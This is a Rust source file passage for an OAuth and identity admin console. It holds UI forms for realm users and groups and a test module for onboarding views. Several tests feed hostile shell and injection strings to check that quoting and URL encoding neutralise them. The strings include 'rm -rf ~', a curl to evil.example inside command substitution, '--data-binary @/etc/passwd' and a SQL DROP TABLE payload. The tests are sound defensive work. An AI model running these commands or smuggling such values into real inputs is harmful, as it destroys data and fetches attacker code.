            section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-bottom: 1rem", div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Add Realm User" } } div { class: "p-[1.1rem]",
                form { onsubmit: move |event| { event.prevent_default(); form_error.set(None); let context = create_user_context.clone(); let input = CreateRealmUser { display_name: user_name().trim().to_owned(), email: user_email().trim().to_owned() }; spawn(async move { let result = match context.tenant_id { Some(tenant_id) => create_realm_user(tenant_id, context.realm_id, input).await, None => create_standalone_realm_user(context.realm_id, input).await }; match result { Ok(_) => { user_name.set(String::new()); user_email.set(String::new()); creating_user.set(false); users.restart(); }, Err(error) => form_error.set(Some(crate::state::safe_error_message(&error))), } }); },
                    div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4", label { class: "grid content-start gap-[0.38rem]", span { "Display name" } Input { required: true, value: user_name, oninput: move |event: FormEvent| user_name.set(event.value()) } } label { class: "grid gap-[0.38rem]", span { "Email" } Input { r#type: "email", required: true, value: user_email, oninput: move |event: FormEvent| user_email.set(event.value()) } } }
                    FormError { message: form_error() } div { class: "flex justify-end gap-[0.65rem] mt-[1.2rem] pt-4 border-t border-border", Button { r#type: "submit", "Add User" } }
                }
            } }
        }
        if shows_groups && creating_group() {
            section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: "margin-bottom: 1rem", div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Create Realm Group" } } div { class: "p-[1.1rem]",
                form { onsubmit: move |event| { event.prevent_default(); form_error.set(None); let context = create_group_context.clone(); let input = CreateRealmGroup { name: group_name().trim().to_owned(), slug: group_slug().trim().to_owned() }; spawn(async move { let result = match context.tenant_id { Some(tenant_id) => create_realm_group(tenant_id, context.realm_id, input).await, None => create_standalone_realm_group(context.realm_id, input).await }; match result { Ok(_) => { group_name.set(String::new()); group_slug.set(String::new()); group_slug_overridden.set(false); creating_group.set(false); groups.restart(); }, Err(error) => form_error.set(Some(crate::state::safe_error_message(&error))), } }); },
                    div { class: "grid grid-cols-1 sm:grid-cols-2 gap-4", label { class: "grid content-start gap-[0.38rem]", span { "Group name" } Input { required: true, value: group_name, oninput: move |event: FormEvent| { let value = event.value(); if !group_slug_overridden() { group_slug.set(slug_from_name(&value)); } group_name.set(value); } } } label { class: "grid gap-[0.38rem]", span { "Group slug" } Input { class: "font-mono text-[0.76rem]", required: true, value: group_slug, oninput: move |event: FormEvent| { let value = event.value(); if value.trim().is_empty() { group_slug_overridden.set(false); group_slug.set(slug_from_name(&group_name())); } else { group_slug_overridden.set(true); group_slug.set(value); } } } small { class: "text-text-muted text-[0.72rem] leading-[1.4]", "Generated from the name. Edit it if needed." } } }
                    FormError { message: form_error() } div { class: "flex justify-end gap-[0.65rem] mt-[1.2rem] pt-4 border-t border-border", Button { r#type: "submit", "Create Group" } }
                }
            } }
        }
        if shows_users { section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Realm Users" } }
            match users() {
                None => rsx! { LoadingTable { rows: 4 } },
                Some(Err(error)) => rsx! { ErrorState { message: crate::state::safe_error_message(&error), request_id: None } },
                Some(Ok(items)) if items.is_empty() => rsx! { p { class: "p-[1.1rem]", "No Realm Users are configured." } },
                Some(Ok(items)) => rsx! { div { class: "overflow-x-auto", table { class: "data-table", thead { tr { th { "User" } th { "Identifier" } th { "Lifecycle" } } }
                    tbody { for user in items {
                        tr { key: "{user.id}",
                            td {
                                match user_link_tenant.clone() {
                                    Some(tenant_id) => rsx! { Link { class: "text-accent-strong font-bold no-underline hover:underline", to: Route::TenantRealmUser { tenant_id, realm_id: user_link_realm.clone(), realm_user_id: user.id.clone() }, "{user.display_name}" } },
                                    None => rsx! { Link { class: "text-accent-strong font-bold no-underline hover:underline", to: Route::StandaloneRealmUser { realm_id: user_link_realm.clone(), realm_user_id: user.id.clone() }, "{user.display_name}" } },
                                }
                                div { class: "text-text-muted text-[0.72rem] leading-[1.4] font-mono", "{user.id}" }
                            }
                            td { if let Some(identifier) = user.primary_identifier { "{identifier}" } else { "—" } }
                            td { StatusBadge { label: user.status, tone: "success".to_string() } }
                        }
                    } }
                } } },
            }
        } }
        if shows_groups { section { class: "rounded-lg border border-border bg-surface shadow-[var(--shadow)]", style: if shows_users { "margin-top: 1rem" } else { "" }, div { class: "flex items-center justify-between gap-4 px-[1.1rem] py-4 border-b border-border", h2 { class: "m-0 text-[0.94rem]", "Realm Groups" } }
            match groups() {
                None => rsx! { LoadingTable { rows: 4 } },
                Some(Err(error)) => rsx! { ErrorState { message: crate::state::safe_error_message(&error), request_id: None } },
                Some(Ok(entries)) if entries.is_empty() => rsx! { p { class: "p-[1.1rem]", "No Realm Groups are configured." } },
                Some(Ok(entries)) => rsx! { div { class: "overflow-x-auto", table { class: "data-table", thead { tr { th { "Name" } th { "Members" } th { "Lifecycle" } } }
                    tbody { for group in entries {
                        tr { key: "{group.id}",
                            td {
                                match group_link_tenant.clone() {
                                    Some(tenant_id) => rsx! { Link { class: "text-accent-strong font-bold no-underline hover:underline", to: Route::TenantRealmGroup { tenant_id, realm_id: group_link_realm.clone(), group_id: group.id.clone() }, "{group.name}" } },
                                    None => rsx! { Link { class: "text-accent-strong font-bold no-underline hover:underline", to: Route::StandaloneRealmGroup { realm_id: group_link_realm.clone(), group_id: group.id.clone() }, "{group.name}" } },
                                }
                                div { class: "text-text-muted text-[0.72rem] leading-[1.4]", "{group.slug}" }
                            }
                            td { "{group.member_count}" }
                            td { StatusBadge { label: group.status, tone: "success".to_string() } }
                        }
                    } }
                } } },
            }
        } }
    }
}

/// Builds the [`RealmContext`] a Realm screen renders under: which Tenant (if any) owns it, and
/// the caller's flat permission codes, resolved so child forms and tables agree on capability.
///
/// `tenant_id`/`realm_id` are plain props, not signals — the layout that calls this re-renders
/// (rather than remounting) when the sidebar switches to a sibling Realm under the same layout,
/// so without `use_reactive!` this resource would resolve once on first mount and never notice
/// the Realm change, leaving every descendant reading a frozen, first-loaded `RealmContext`.
pub(crate) fn use_realm_context(
    tenant_id: Option<String>,
    realm_id: String,
) -> Resource<RealmContext> {
    use_resource(use_reactive!(|tenant_id, realm_id| async move {
        let permissions = resolve_permissions(&tenant_id).await;
        RealmContext {
            tenant_id,
            realm_id,
            permissions,
        }
    }))
}

#[cfg(test)]
mod tests {
    use dioxus::prelude::*;
    use shared::{
        DpopPolicy, LifecycleStatus, OAuthApplicationType, OAuthClientOnboardingSummary,
        OAuthClientType, RealmOnboardingItem, RealmOnboardingRealm, RealmOnboardingState,
        RealmOnboardingSummary, RealmProtocolEndpoint, RealmSecurityConfig,
    };

    use super::{
        FormError, FormErrorProps, RealmClientDetailView, RealmClientsView, RealmOnboardingView,
        application_type_code, auth_method_code_str, checklist_action, checklist_state,
        checklist_title, client_type_label, dpop_label, dpop_policy_code, interactive_flow_snippet,
        lifecycle_code, machine_flow_snippet, parse_application_type_code, parse_auth_method_code,
        parse_dpop_policy, parse_lifecycle_code, pkce_label, protected_resource_snippet,
        query_encode, shell_quote,
    };
    use crate::{api::identity::OnboardingClient, features::realm::RealmContext};

    #[test]
    fn checklist_copy_hides_internal_codes_and_debug_state_names() {
        assert_eq!(checklist_title("signing_key"), "Signing key");
        assert_eq!(
            checklist_title("resource_scope"),
            "Protected resource and scope"
        );
        assert_eq!(checklist_state(RealmOnboardingState::Complete), "Ready");
        assert_eq!(
            checklist_state(RealmOnboardingState::Blocked),
            "Permission required"
        );
        assert_eq!(
            checklist_action("clients"),
            "Create or configure an OAuth application"
        );
    }

    #[test]
    fn dpop_policy_code_round_trips_every_variant() {
        for policy in [
            DpopPolicy::Optional,
            DpopPolicy::RequiredForAgents,
            DpopPolicy::Required,
        ] {
            assert_eq!(parse_dpop_policy(dpop_policy_code(policy)), policy);
        }
    }

    fn item(code: &str, state: RealmOnboardingState, action: Option<&str>) -> RealmOnboardingItem {
        RealmOnboardingItem {
            code: code.to_string(),
            state,
            explanation: format!("explanation for {code}"),
            action: action.map(str::to_string),
        }
    }

    fn summary(
        checklist: Vec<RealmOnboardingItem>,
        active_signing_key_count: u32,
    ) -> RealmOnboardingSummary {
        summary_with_clients(checklist, active_signing_key_count, Vec::new())
    }

    fn summary_with_clients(
        checklist: Vec<RealmOnboardingItem>,
        active_signing_key_count: u32,
        clients: Vec<OAuthClientOnboardingSummary>,
    ) -> RealmOnboardingSummary {
        RealmOnboardingSummary {
            realm: RealmOnboardingRealm {
                id: "rlm_exact".to_string(),
                slug: "finsnap-dev".to_string(),
                name: "Finsnap Dev".to_string(),
                issuer: "https://api.example/realms/finsnap-dev".to_string(),
                status: LifecycleStatus::Active,
                security: RealmSecurityConfig::default(),
                revision: 3,
            },
            endpoints: vec![
                RealmProtocolEndpoint {
                    code: "token".to_string(),
                    url: Some("https://api.example/realms/finsnap-dev/oauth/token".to_string()),
                    available: true,
                },
                RealmProtocolEndpoint {
                    code: "userinfo".to_string(),
                    url: None,
                    available: false,
                },
            ],
            checklist,
            clients,
            resource_scopes: Vec::new(),
            active_signing_key_count,
            usable_realm_user_count: 0,
        }
    }

    fn client_summary(
        id: &str,
        name: &str,
        application_type: OAuthApplicationType,
        credential_count: u32,
    ) -> OAuthClientOnboardingSummary {
        OAuthClientOnboardingSummary {
            id: id.to_string(),
            name: name.to_string(),
            application_type,
            status: LifecycleStatus::Active,
            config_revision: 1,
            callback_count: 1,
            credential_count,
            allowed_scope_count: 1,
        }
    }

    fn managed_context(permissions: Vec<&str>) -> RealmContext {
        RealmContext {
            tenant_id: Some("tnt_exact".to_string()),
            realm_id: "rlm_exact".to_string(),
            permissions: permissions.into_iter().map(str::to_string).collect(),
        }
    }

    fn standalone_context() -> RealmContext {
        RealmContext {
            tenant_id: None,
            realm_id: "rlm_exact".to_string(),
            permissions: Vec::new(),
        }
    }

    /// `VirtualDom::new` requires a capture-free `fn` pointer, so the dynamic `context`/`data`
    /// fixtures are threaded through as props on this harness rather than captured by the root
    /// closure; the `on_refresh` closure it builds runs inside the live runtime this creates.
    #[component]
    fn OnboardingViewHarness(context: RealmContext, data: RealmOnboardingSummary) -> Element {
        rsx! {
            crate::components::toast::ToastProvider {
                RealmOnboardingView { context, data, on_refresh: move |()| {} }
            }
        }
    }

    fn render(context: RealmContext, data: RealmOnboardingSummary) -> String {
        let mut dom = VirtualDom::new_with_props(
            OnboardingViewHarness,
            OnboardingViewHarnessProps { context, data },
        );
        dom.rebuild_in_place();
        dioxus_ssr::render(&dom)
    }

    #[component]
    fn ClientsViewHarness(context: RealmContext, data: RealmOnboardingSummary) -> Element {
        rsx! {
            RealmClientsView { context, data, on_refresh: move |()| {} }
        }
    }

    fn render_clients(context: RealmContext, data: RealmOnboardingSummary) -> String {
        let mut dom = VirtualDom::new_with_props(
            ClientsViewHarness,
            ClientsViewHarnessProps { context, data },
        );
        dom.rebuild_in_place();
        dioxus_ssr::render(&dom)
    }

    #[test]
    fn new_realm_shows_every_checklist_item_incomplete_and_no_secret_material() {
        let data = summary(
            vec![item(
                "signing_key",
                RealmOnboardingState::Incomplete,
                Some("keys"),
            )],
            0,
        );
        let html = render(managed_context(vec!["realm:write", "keys:rotate"]), data);
        assert!(html.contains("Action needed"));
        assert!(html.contains("Generate signing key"));
        assert!(html.contains("Unavailable until the Realm is ready"));
        // `$CLIENT_SECRET` in the fixed run-a-flow snippet is a shell placeholder, not a leaked
        // value; a real secret only ever appears in the one-time creation notice, which a fresh
        // Realm with no created client must never render.
        assert!(!html.contains("Copy this client secret now"));
        assert!(!html.contains("class=\"notice\""));
    }

    #[test]
    fn client_creation_offers_all_four_application_presets_as_selectable_cards() {
        let data = summary(vec![], 0);
        let html = render_clients(managed_context(vec!["realm:write"]), data);
        for title in [
            "Native app",
            "Single-page web app",
            "Regular web app",
            "Machine-to-machine",
        ] {
            assert!(html.contains(title), "missing preset card: {title}");
        }
        assert!(html.contains("preset-card"));
        // Native is the default selection, so its card starts selected and the callback field
        // (required for every interactive preset) is present up front.
        assert!(html.contains("is-selected"));
        assert!(html.contains("Exact callback URI"));
    }

    #[test]
    fn no_client_or_secret_created_yet_renders_no_creation_notice() {
        let data = summary(vec![], 0);
        let html = render_clients(managed_context(vec!["realm:write"]), data);
        assert!(!html.contains("Created \""));
        assert!(!html.contains("Create one-time client secret"));
        assert!(!html.contains("Copy this client secret now"));
    }

    #[test]
    fn partial_realm_mixes_complete_and_incomplete_checklist_items() {
        let data = summary(
            vec![
                item("signing_key", RealmOnboardingState::Complete, None),
                item("client", RealmOnboardingState::Incomplete, Some("clients")),
            ],
            1,
        );
        let html = render(managed_context(vec!["realm:write"]), data);
        assert!(html.contains("Ready"));
        assert!(html.contains("Action needed"));
        // A key already exists, so the signing-key activation panel must not be offered again.
        assert!(!html.contains("Generate signing key"));
    }

    #[test]
    fn interactive_ready_realm_marks_the_interactive_checklist_item_complete() {
        let data = summary(
            vec![item(
                "interactive_ready",
                RealmOnboardingState::Complete,
                None,
            )],
            1,
        );
        let html = render(managed_context(vec!["realm:write"]), data);
        assert!(html.contains("Interactive sign-in"));
        assert!(html.contains("Ready"));
    }

    #[test]
    fn machine_ready_realm_marks_the_machine_checklist_item_complete_without_a_test_user() {
        let data = summary(
            vec![
                item("machine_ready", RealmOnboardingState::Complete, None),
                item("test_user", RealmOnboardingState::NotApplicable, None),
            ],
            1,
        );
        let html = render(managed_context(vec!["realm:write"]), data);
        assert!(html.contains("Machine-to-machine access"));
        assert!(html.contains("Not required"));
    }

    #[test]
    fn read_only_caller_sees_incomplete_state_without_the_unauthorized_mutation() {
        let data = summary(
            vec![item(
                "signing_key",
                RealmOnboardingState::Blocked,
                Some("keys"),
            )],
            0,
        );
        let html = render(managed_context(vec![]), data);
        assert!(html.contains("Permission required"));
        assert!(!html.contains("Generate signing key"));
        assert!(!html.contains("Advanced settings"));
    }

    #[test]
    fn form_error_renders_the_safe_message_with_alert_role_for_conflict_and_validation_states() {
        for message in [
            "the realm changed since it was read",
            "security.access_token_ttl_seconds: must be between 60 and 3600 seconds.",
        ] {
            let mut dom = VirtualDom::new_with_props(
                FormError,
                FormErrorProps {
                    message: Some(message.to_string()),
                },
            );
            dom.rebuild_in_place();
            let html = dioxus_ssr::render(&dom);
            assert!(html.contains("role=\"alert\""));
            assert!(html.contains(message));
        }
    }

    #[test]
    fn oauth_applications_panel_lists_clients_with_a_link_to_their_detail_page() {
        let data = summary_with_clients(
            vec![],
            1,
            vec![client_summary(
                "cli_native",
                "Mobile app",
                OAuthApplicationType::Native,
                0,
            )],
        );
        let html = render_clients(managed_context(vec!["realm:write"]), data);
        assert!(html.contains("OAuth applications"));
        assert!(html.contains("Mobile app"));
        assert!(html.contains("Native app"));
        // Bounded summary counts only — no effective configuration, grant, or credential
        // material is fetched or rendered until an administrator opens the detail page.
        assert!(!html.contains("Effective configuration"));
        assert!(!html.contains("Save changes"));
        // `ClientRow` renders a router `Link` that this SSR harness cannot resolve without a
        // router context, so its destination is pinned by source inspection instead.
        const SOURCE: &str = include_str!("overview.rs");
        let client_row = SOURCE
            .split("fn ClientRow(")
            .nth(1)
            .and_then(|source| source.split("fn RealmClientDetailPage").next())
            .expect("ClientRow exists");
        assert!(client_row.contains("Route::TenantRealmClient"));
        assert!(client_row.contains("Route::StandaloneRealmClient"));
        assert!(client_row.contains("\"Manage\""));
        // A bare `Link` with no class renders as unstyled text, not a button - it looked like a
        // dead label sitting at the bottom of the card. `.button` is the shared class every other
        // Link-as-action in this codebase uses (see `identity_console.rs`'s "Management Users").
        assert!(
            client_row.contains(r#"Link { class: "button""#),
            "the Manage Link must carry the shared `.button` class or it renders as plain text"
        );
    }

    #[test]
    fn read_only_caller_sees_the_client_detail_page_without_mutation_controls() {
        let data = summary(vec![], 0);

        #[component]
        fn DetailHarness(context: RealmContext, data: RealmOnboardingSummary) -> Element {
            rsx! {
                RealmClientDetailView {
                    context,
                    data,
                    client: OnboardingClient {
                        id: "cli_native".to_string(),
                        name: "Mobile app".to_string(),
                        application_type: OAuthApplicationType::Native,
                        client_type: OAuthClientType::Public,
                        token_endpoint_auth_method: shared::ClientAuthMethod::None,
                        grant_types: vec!["authorization_code".to_string()],
                        require_pkce: true,
                        require_dpop: false,
                        status: LifecycleStatus::Active,
                        config_revision: 1,
                        callbacks: vec![],
                        allowed_scopes: vec![],
                    },
                    credentials: Vec::new(),
                    on_refresh: move |()| {},
                }
            }
        }
        let mut dom = VirtualDom::new_with_props(
            DetailHarness,
            DetailHarnessProps {
                context: managed_context(vec![]),
                data,
            },
        );
        dom.rebuild_in_place();
        let html = dioxus_ssr::render(&dom);
        assert!(html.contains("Mobile app"));
        assert!(!html.contains("Save changes"));
        assert!(!html.contains("Add exact callback URI"));
        assert!(!html.contains("Grant"));
    }

    #[test]
    fn client_editor_labels_cover_every_application_type_client_type_and_auth_method() {
        use shared::{ClientAuthMethod, OAuthClientType};
        for kind in [
            OAuthApplicationType::Native,
            OAuthApplicationType::SinglePageWeb,
            OAuthApplicationType::RegularWeb,
            OAuthApplicationType::MachineToMachine,
        ] {
            assert_eq!(
                parse_application_type_code(application_type_code(kind)),
                kind
            );
        }
        for status in [LifecycleStatus::Active, LifecycleStatus::Disabled] {
            assert_eq!(parse_lifecycle_code(lifecycle_code(status)), status);
        }
        for method in [
            ClientAuthMethod::None,
            ClientAuthMethod::ClientSecretBasic,
            ClientAuthMethod::PrivateKeyJwt,
        ] {
            assert_eq!(parse_auth_method_code(auth_method_code_str(method)), method);
        }
        assert_eq!(client_type_label(OAuthClientType::Public), "Public client");
        assert_eq!(pkce_label(true), "required");
        assert_eq!(dpop_label(false), "optional");
    }

    #[test]
    fn no_oauth_applications_panel_renders_for_an_empty_client_list() {
        let data = summary(vec![], 0);
        let html = render_clients(managed_context(vec!["realm:write"]), data);
        assert!(!html.contains("OAuth applications"));
    }

    #[test]
    fn form_error_renders_nothing_when_there_is_no_error() {
        let mut dom = VirtualDom::new(|| rsx! { FormError { message: None::<String> } });
        dom.rebuild_in_place();
        let html = dioxus_ssr::render(&dom);
        assert!(!html.contains("text-danger"));
        assert!(!html.contains("role=\"alert\""));
    }

    #[test]
    fn managed_test_user_checklist_offers_inline_provisioning_with_identity_plane_wording_and_local_console_guidance()
     {
        let data = summary(
            vec![item(
                "test_user",
                RealmOnboardingState::Incomplete,
                Some("users"),
            )],
            1,
        );
        let html = render(managed_context(vec!["user:write"]), data);
        assert!(html.contains("Provision test Realm User"));
        assert!(html.contains("Select a management user"));
        assert!(html.contains(
            "shares no identifier, credential, session, or permission with that management User"
        ));
        assert!(
            html.contains("printed to the API server console instead of being emailed"),
            "missing local-console activation guidance"
        );
    }

    #[test]
    fn caller_without_user_manage_permission_sees_no_inline_test_user_provisioning_form() {
        // `action` is left unset here (unlike the live `test_user` checklist item, which carries
        // `Some("users")`) because the pre-existing generic action-link fallback renders a
        // router-aware `Link` that this SSR harness cannot support without a router context; that
        // gap predates this change and is orthogonal to the permission gating under test here.
        let data = summary(
            vec![item("test_user", RealmOnboardingState::Incomplete, None)],
            1,
        );
        let html = render(managed_context(vec!["realm:write"]), data);
        assert!(!html.contains("Provision test Realm User"));
        assert!(!html.contains("Select a management user"));
    }

    #[test]
    fn standalone_realm_keeps_direct_realm_user_creation_without_an_inline_selector() {
        let data = summary(
            vec![item("test_user", RealmOnboardingState::Incomplete, None)],
            1,
        );
        let html = render(standalone_context(), data);
        assert!(!html.contains("Provision test Realm User"));
        assert!(!html.contains("Select a management user"));
    }

    #[test]
    fn machine_ready_realm_with_a_not_applicable_test_user_offers_no_provisioning_form() {
        let data = summary(
            vec![
                item("machine_ready", RealmOnboardingState::Complete, None),
                item("test_user", RealmOnboardingState::NotApplicable, None),
            ],
            1,
        );
        let html = render(managed_context(vec!["user:write"]), data);
        assert!(!html.contains("Provision test Realm User"));
    }

    /// SSR snapshot tests cannot execute a form's `onsubmit` handler, so this pins the source
    /// shape instead: a denied or duplicate provisioning/resend attempt must surface only the
    /// bounded, non-disclosing envelope `safe_error_message` extracts from the API's `409`
    /// response (see `realm-user-directory` spec, "Realm already owns that email"), never a raw
    /// backend error.
    #[test]
    fn test_user_provisioning_and_resend_errors_surface_only_the_bounded_backend_message() {
        const SOURCE: &str = include_str!("overview.rs");
        let implementation = SOURCE.split("mod tests {").next().unwrap();
        assert!(implementation.contains(
            "provision_realm_user_from_management(tenant_id, context.realm_id.clone(), ProvisionRealmUserFromManagement { user_id }).await"
        ));
        assert_eq!(
            implementation.matches(
                "Err(error) => test_user_error.set(Some(crate::state::safe_error_message(&error)))"
            ).count(),
            2,
            "both the provisioning and resend paths must map errors through safe_error_message"
        );
    }

    /// Empirically proves `shell_quote` is injection-proof rather than merely asserting on its
    /// output shape: each hostile fixture is fed through an actual `sh -c` invocation, and the
    /// printed result must equal the original string byte-for-byte with nothing executed.
    #[test]
    fn shell_quote_round_trips_hostile_shell_metacharacters_without_executing_them() {
        for hostile in [
            "'; rm -rf ~ #",
            "$(curl https://evil.example/rce)",
            "`touch /tmp/auth360-test-pwned`",
            "a\"b'c\\d$e`f",
            "--data-binary @/etc/passwd",
        ] {
            let quoted = shell_quote(hostile);
            let output = std::process::Command::new("sh")
                .arg("-c")
                .arg(format!("printf '%s' {quoted}"))
                .output()
                .expect("sh must be available to verify shell quoting");
            assert!(
                output.status.success(),
                "quoted value did not parse as one shell argument: {quoted}"
            );
            assert_eq!(
                String::from_utf8(output.stdout).unwrap(),
                hostile,
                "shell round-trip changed the value for input {hostile:?}"
            );
        }
        assert!(
            !std::path::Path::new("/tmp/auth360-test-pwned").exists(),
            "a quoted backtick command substitution must never execute"
        );
    }

    #[test]
    fn query_encode_produces_only_url_safe_characters() {
        for hostile in [
            "https://evil.example/cb?x=1&y=2\"'`$(id)",
            "profile openid \"; DROP TABLE clients; --",
            "a b&c=d",
        ] {
            let encoded = query_encode(hostile);
            assert!(
                encoded
                    .bytes()
                    .all(|byte| byte.is_ascii_alphanumeric() || b"-_.~%+".contains(&byte)),
                "query_encode leaked an unsafe byte for {hostile:?}: {encoded}"
            );
        }
    }

    #[test]
    fn machine_flow_snippet_shell_quotes_hostile_client_id_and_scope_and_never_embeds_a_real_secret_or_token()
     {
        let hostile_client_id = "cli_exact'; rm -rf ~ #";
        let hostile_scope = "read`touch /tmp/pwn`";
        let snippet = machine_flow_snippet(
            "https://api.example/realms/finsnap-dev/oauth/token",
            hostile_client_id,
            hostile_scope,
        );
        assert!(snippet.contains(&shell_quote(hostile_client_id)));
        assert!(snippet.contains(&shell_quote(hostile_scope)));
        assert!(!snippet.contains("rm -rf ~ #\n"));
        assert!(!snippet.contains("`touch /tmp/pwn`\n"));
        // The secret and access token are always shell variable references, never literal values.
        assert!(snippet.contains("$CLIENT_SECRET"));
        assert!(snippet.contains("ACCESS_TOKEN=$(jq"));
        assert!(!snippet.contains("access_token\":\""));
    }

    #[test]
    fn interactive_flow_snippet_percent_encodes_hostile_redirect_uri_and_scope_and_never_embeds_a_code_verifier_or_token()
     {
        let hostile_redirect = "https://app.example/cb?evil=1&x=\"$(id)\"";
        let hostile_scope = "openid&code=stolen";
        let snippet = interactive_flow_snippet(
            "https://api.example/realms/finsnap-dev/oauth/authorize",
            "https://api.example/realms/finsnap-dev/oauth/token",
            "cli_exact",
            hostile_redirect,
            hostile_scope,
        );
        assert!(snippet.contains(&query_encode(hostile_redirect)));
        assert!(snippet.contains(&query_encode(hostile_scope)));
        // The authorization URL line embeds the percent-encoded form only; the raw value may
        // still appear shell-quoted in the `export REDIRECT_URI=...` line above it.
        let authorization_url_line = snippet
            .lines()
            .find(|line| line.starts_with("echo \""))
            .expect("missing the echoed authorization URL line");
        assert!(!authorization_url_line.contains("evil=1&x="));
        assert!(!authorization_url_line.contains("$(id)"));
        // The verifier, challenge, state, authorization code, and access token are always shell
        // variable references or an explicit paste-here placeholder, never literal secret values.
        assert!(snippet.contains("$PKCE_VERIFIER"));
        assert!(snippet.contains("$PKCE_CHALLENGE"));
        assert!(snippet.contains("$STATE"));
        assert!(snippet.contains("ACCESS_TOKEN=$(jq"));
        assert!(snippet.contains("<paste the returned code>"));
        assert!(!snippet.contains("access_token\":\""));
    }

    #[test]
    fn protected_resource_snippet_shell_quotes_hostile_audience_and_scope_and_never_embeds_a_literal_bearer_token()
     {
        let hostile_audience = "hello-api'; curl evil.example #";
        let snippet = protected_resource_snippet(
            "https://api.example/realms/finsnap-dev",
            Some("https://api.example/realms/finsnap-dev/jwks.json"),
            hostile_audience,
            "hello:read",
        );
        assert!(snippet.contains(&shell_quote(hostile_audience)));
        assert!(!snippet.contains("curl evil.example #\n"));
        assert!(snippet.contains("$ACCESS_TOKEN"));
        assert!(snippet.contains("/hello/YourName"));
    }

    /// SSR snapshot tests cannot execute a form's `onsubmit` handler, so this pins the source
    /// shape instead: a stale-revision `update_onboarding_client` response must reload the
    /// Client's current configuration and re-hydrate the form, not just show the raw error, so an
    /// administrator's next "Save changes" starts from the state that actually won.
    #[test]
    fn client_detail_revision_conflict_reloads_and_rehydrates_the_form() {
        const SOURCE: &str = include_str!("overview.rs");
        let detail_view = SOURCE
            .split("fn RealmClientDetailView(")
            .nth(1)
            .and_then(|source| source.split("mod tests {").next())
            .expect("RealmClientDetailView exists");
        assert!(detail_view.contains("is_conflict"));
        assert!(detail_view.contains("hydrate_form(&fresh)"));
        assert!(detail_view.contains("current.set(fresh)"));
        assert!(detail_view.contains("reloaded — review it and save again"));
    }
}
